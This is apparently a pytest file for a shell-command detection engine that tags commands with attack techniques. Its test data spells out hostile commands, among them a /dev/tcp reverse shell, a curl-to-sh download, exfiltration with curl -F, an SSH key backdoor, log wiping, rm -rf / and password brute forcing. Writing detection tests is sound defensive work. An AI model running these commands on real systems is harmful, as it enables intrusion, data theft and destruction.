"""D-425: the technique detection layer cdp-detect-v1 (ai_core/detection)."""
import ast
import json
import time
from pathlib import Path

import pytest

from ai_core.detection import engine as E

ROOT = Path(__file__).resolve().parents[2]
CAT = E.default()

# One command each rule must match (the catalogue builder's docstring asks for one per rule).
POSITIVE = {
    "DET-DIS-001": "uname -a", "DET-DIS-002": "whoami", "DET-DIS-003": "cat /etc/passwd", "DET-DIS-004": "ps aux",
    "DET-DIS-005": "ifconfig", "DET-DIS-006": "ls -la /tmp", "DET-DIS-007": "which wget", "DET-DIS-008": "nmap -sS 10.0.0.0/24",
    "DET-DIS-009": "crontab -l", "DET-DIS-010": "cat ~/.ssh/known_hosts",
    "DET-EXE-001": "wget http://198.51.100.7/a.sh", "DET-EXE-002": "curl -s http://198.51.100.7/i | sh",
    "DET-EXE-003": "./a.sh", "DET-EXE-004": "chmod +x a.sh", "DET-EXE-005": "python3 -c 'print(1)'",
    "DET-EXE-006": "nohup ./a &", "DET-EXE-007": "echo ZWNobyBoaQ== | base64 -d | bash",
    "DET-PER-001": "(crontab -l; echo '* * * * * /tmp/a') | crontab -",
    "DET-PER-002": "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "DET-PER-003": "useradd -m backup",
    "DET-PER-004": "echo root:x | chpasswd", "DET-PER-005": "systemctl enable evil.service",
    "DET-PER-006": "echo /tmp/a >> ~/.bashrc", "DET-PER-007": "echo /tmp/l.so > /etc/ld.so.preload",
    "DET-DEF-001": "history -c", "DET-DEF-002": "rm -rf /var/log/*", "DET-DEF-003": "chattr +i /tmp/a",
    "DET-DEF-004": "iptables -F", "DET-DEF-005": "setenforce 0", "DET-DEF-006": "pkill -9 kdevtmpfs",
    "DET-DEF-007": "mkdir /tmp/.cache-x", "DET-DEF-008": "cp a /tmp/kworker", "DET-DEF-009": "base64 -d a.b64 > a",
    "DET-DEF-010": "echo " + "QUJD" * 50 + " > a", "DET-DEF-011": "cd /dev/shm",
    "DET-IMP-001": "rm -rf /", "DET-IMP-002": "./x -o stratum+tcp://pool.example:3333",
    "DET-IMP-003": "kill -9 -1",
    "DET-OTH-001": "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "DET-OTH-002": "cat /etc/shadow",
    "DET-OTH-003": "hydra -l root -P p.txt ssh://10.0.0.5", "DET-OTH-004": "ssh root@203.0.113.5",
    "DET-OTH-005": "ssh -D 1080 user@203.0.113.5", "DET-OTH-006": "curl -F f=@/etc/hosts http://198.51.100.7/u",
    "DET-OTH-007": "tar czf /tmp/a.tgz /home", "DET-OTH-008": "docker run --privileged -it alpine",
    "DET-OTH-009": "sudo -l",
}
BENIGN = ["cd /", "echo hello", "exit", "pwd", "clear", "cat /root/.ssh/config", "ls -la ~/.ssh", "cd ~/.ssh",
          "grep root /etc/passwd", "date", "history"]


def ids(*commands):
    return {d["rule_id"] for d in E.detect(list(commands))["detections"]}


def test_catalogue_loads_and_every_rule_has_a_positive_example():
    assert CAT.version.startswith("cdp-detect-v1@sha256:")
    assert {r.rule_id for r in CAT.rules} == set(POSITIVE)
    for rid, cmd in POSITIVE.items():
        assert rid in ids(cmd), (rid, cmd)


@pytest.mark.parametrize("cmd", BENIGN)
def test_benign_and_read_only_commands_raise_nothing_above_low(cmd):
    sev = {r.rule_id: r.severity for r in CAT.rules}
    assert all(sev[i] == "low" for i in ids(cmd)), (cmd, ids(cmd))


def test_known_false_positive_traps():
    assert "DET-PER-002" not in ids("cat /root/.ssh/config")       # reading the key store is not persistence
    assert "DET-PER-001" not in ids("crontab -l") and "DET-DIS-009" in ids("crontab -l")
    assert "DET-PER-004" not in ids("cat /etc/passwd")             # the passwd path is not a password change
    assert "DET-DEF-006" not in ids("kill -9 -1") and "DET-IMP-003" in ids("kill -9 -1")
    assert "DET-DEF-010" not in ids("echo ssh-rsa " + "A" * 300 + " >> ~/.ssh/authorized_keys")
    assert "DET-IMP-001" not in ids("rm -rf /tmp/x") and "DET-IMP-001" in ids("rm -rf /usr")
    # D-429: asking whether a download tool exists is not a download; using it after asking still is
    assert "DET-EXE-001" not in ids("which wget") and "DET-EXE-001" not in ids("which wget curl tftp")
    assert "DET-EXE-001" not in ids("command -v curl") and "DET-EXE-001" in ids("which wget && wget http://198.51.100.7/a")
    assert "DET-DEF-011" not in ids("ls /dev/shm.bak")


# D-429: one example per rule of the live fallback ruleset cdp-rules-v2. The technique rules must give the same label,
# so the "rules" side of the hybrid view covers everything the fallback knows. Three differences are deliberate
# (guideline v1.1 and the dataset's conventions) and stay listed here: the technique rules do not count them.
FALLBACK_EXAMPLES = {
    "R-PER-001": "crontab -l", "R-PER-002": "mkdir -p ~/.ssh", "R-PER-003": "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys",
    "R-PER-004": "echo root:x | chpasswd", "R-PER-005": "passwd root", "R-DIS-001": "uname -a", "R-DIS-002": "lscpu",
    "R-DIS-003": "cat /proc/cpuinfo", "R-DIS-004": "free -m", "R-DIS-005": "nproc", "R-DIS-006": "whoami", "R-DIS-007": "w",
    "R-DIS-009": "netstat -an", "R-DIS-010": "ps aux", "R-DIS-011": "top", "R-DIS-012": "ls -la",
    "R-DIS-014": "cat /proc/mounts", "R-DIS-015": "which wget", "R-EXE-001": "chmod +x a", "R-EXE-002": "nohup ./a &",
    "R-EXE-003": "./a", "R-DEF-001": "chattr +i a", "R-DEF-002": "cd /dev/shm",
}
DELIBERATE = {
    "R-PER-003": "cat ~/.ssh/authorized_keys",        # reading the key store is Discovery (guideline v1.1 section 5)
    "R-EXE-001": "chmod 600 ~/.ssh/authorized_keys",  # only chmod +x makes something executable
    "R-EXE-003": "scp -P 22 root@203.0.113.5:/etc/passwd ./loot",   # ./ as an argument runs nothing
}


def test_technique_rules_cover_every_fallback_rule():
    from ai_core.orchestrator.fallback_rules import RuleEngineV2
    from ai_core.sessions.fullsession import build_full_session
    eng = RuleEngineV2()
    assert {r.rule_id for r in eng.rules} == set(FALLBACK_EXAMPLES)
    for rid, cmd in FALLBACK_EXAMPLES.items():
        fallback = {e.rule_id: e.label for e in eng.evaluate(build_full_session([cmd]))}
        assert rid in fallback, (rid, cmd)                           # the example really is that fallback rule
        assert fallback[rid] in E.detect([cmd])["labels"], (rid, cmd)
    for rid, cmd in DELIBERATE.items():
        fallback = {e.rule_id: e.label for e in eng.evaluate(build_full_session([cmd]))}
        assert rid in fallback and fallback[rid] not in E.detect([cmd])["labels"], (rid, cmd)


def test_result_shape_order_and_no_command_text():
    cmds = ["uname -a", "foo-unknown-tool --x", "wget http://198.51.100.7/secret-path.sh", "cd /"]
    r = E.detect(cmds)
    assert [d["rule_id"] for d in r["detections"]] == ["DET-DIS-001", "DET-EXE-001"]
    assert r["detections"][1]["commands"] == [3] and r["unexplained_commands"] == [2]
    assert r["commands_scanned"] == 4 and r["labels"] == ["Discovery", "Execution"]
    assert r["highest_severity"] == "medium"
    blob = json.dumps(r)
    assert "secret-path" not in blob and "foo-unknown-tool" not in blob
    assert E.summary(r) == {"techniques": ["T1082", "T1105"], "rules": ["DET-DIS-001", "DET-EXE-001"],
                            "labels": ["Discovery", "Execution"], "highest_severity": "medium", "unexplained": 1}


def test_empty_input():
    r = E.detect([])
    assert r["detections"] == [] and r["labels"] == [] and r["highest_severity"] is None


def test_matching_time_is_bounded_on_hostile_input():
    hostile = ["a" * 200_000, "rm " + "-r " * 5000 + "x", "curl " + "x" * 50_000 + " |", "/" * 100_000,
               "chmod " + "7" * 50_000, ("echo " + "A" * 5000 + ";") * 20]
    t0 = time.perf_counter()
    E.detect(hostile)
    assert time.perf_counter() - t0 < 2.0


def test_fuse_marks_where_each_label_comes_from():
    rows = E.fuse(["Discovery", "Harmless"], ["Discovery", "Persistence"], method="distilbert")
    assert rows == [{"label": "Discovery", "source": "confirmed", "model_method": "distilbert"},
                    {"label": "Harmless", "source": "model_only", "model_method": "distilbert"},
                    {"label": "Persistence", "source": "rules_only", "model_method": None}]
    assert E.fuse(None, []) == []


@pytest.mark.parametrize("bad", [
    {"catalogue": "other", "rules": []},
    {"catalogue": "cdp-detect-v1", "rules": [{"id": "X-1"}]},
    {"catalogue": "cdp-detect-v1", "rules": [dict(id="DET-AAA-001", technique="T1082", name="n", tactic="t",
                                                   label="Harmless", severity="low", pattern="x", description="d")]},
    {"catalogue": "cdp-detect-v1", "rules": [dict(id="DET-AAA-001", technique="T1082", name="n", tactic="t",
                                                   label="Other", severity="low", pattern="(", description="d")]},
])
def test_malformed_catalogues_are_rejected(tmp_path, bad):
    p = tmp_path / "c.json"
    p.write_text(json.dumps(bad))
    with pytest.raises(E.CatalogueError):
        E.load(p)


def test_the_builder_reproduces_the_committed_catalogue(tmp_path):
    import runpy
    import sys
    out = tmp_path / "c.json"
    argv = sys.argv
    try:
        sys.argv = ["build", str(out)]
        runpy.run_path(str(ROOT / "scripts/hybrid/build_detection_catalogue.py"), run_name="__main__")
    finally:
        sys.argv = argv
    assert out.read_bytes() == E.CATALOGUE_PATH.read_bytes()


def _imports(path: Path) -> set:
    tree = ast.parse(path.read_text())
    mods = set()
    for n in ast.walk(tree):
        if isinstance(n, ast.Import):
            mods |= {a.name for a in n.names}
        elif isinstance(n, ast.ImportFrom):
            mods.add("." * n.level + (n.module or ""))
    return mods


def test_detection_is_standard_library_only():
    for p in (ROOT / "ai_core/detection").glob("*.py"):
        assert all(m.startswith(".") or m.split(".")[0] in {"__future__", "hashlib", "json", "re", "dataclasses",
                                                             "pathlib", "typing"} for m in _imports(p)), p


def test_the_agent_and_the_decision_path_never_import_detection():
    for pkg in ("ai_core/adaptive", "ai_core/orchestrator", "ai_core/rl", "ai_core/observations", "controller",
                "safety_guard"):
        for p in (ROOT / pkg).rglob("*.py"):
            assert not any("detection" in m for m in _imports(p)), p


def test_labels_at_cuts_after_the_nth_non_empty_command():
    """D-428: a classification's command_count skips empty lines; the stored command list keeps them."""
    cmds = ["uname -a", "", "history -c", "wget http://198.51.100.7/a"]
    found = E.detect(cmds)
    assert E.labels_at(found, cmds, 1) == ["Discovery"]
    assert E.labels_at(found, cmds, 2) == ["Defense Evasion", "Discovery"]
    assert E.labels_at(found, cmds, 3) == E.labels_at(found, cmds, 99) == found["labels"]
    assert E.labels_at(found, cmds, 0) == [] and E.labels_at(found, cmds, None) == found["labels"]
    for n in range(4):
        assert E.labels_at(found, cmds, n) == E.detect([c for c in cmds if c][:n])["labels"]


def test_shared_technique_ids_get_one_neutral_name():
    """D-428: the overview groups by technique ID; a rule's own case must not name the others' commands."""
    names = E.technique_names()
    assert names["T1053.003"] == "Scheduled Task/Job: Cron" and names["T1059.004"] == "Unix Shell"
    assert names["T1027"] == "Obfuscated Files or Information" and names["T1562.001"] == "Impair Defenses"
    assert names["T1082"] == "System Information Discovery"                       # an ID used by one rule keeps its name
    assert names["T1021.004"] == "Remote Services: SSH (lateral movement)"
    assert set(names) == {r.technique for r in CAT.rules}
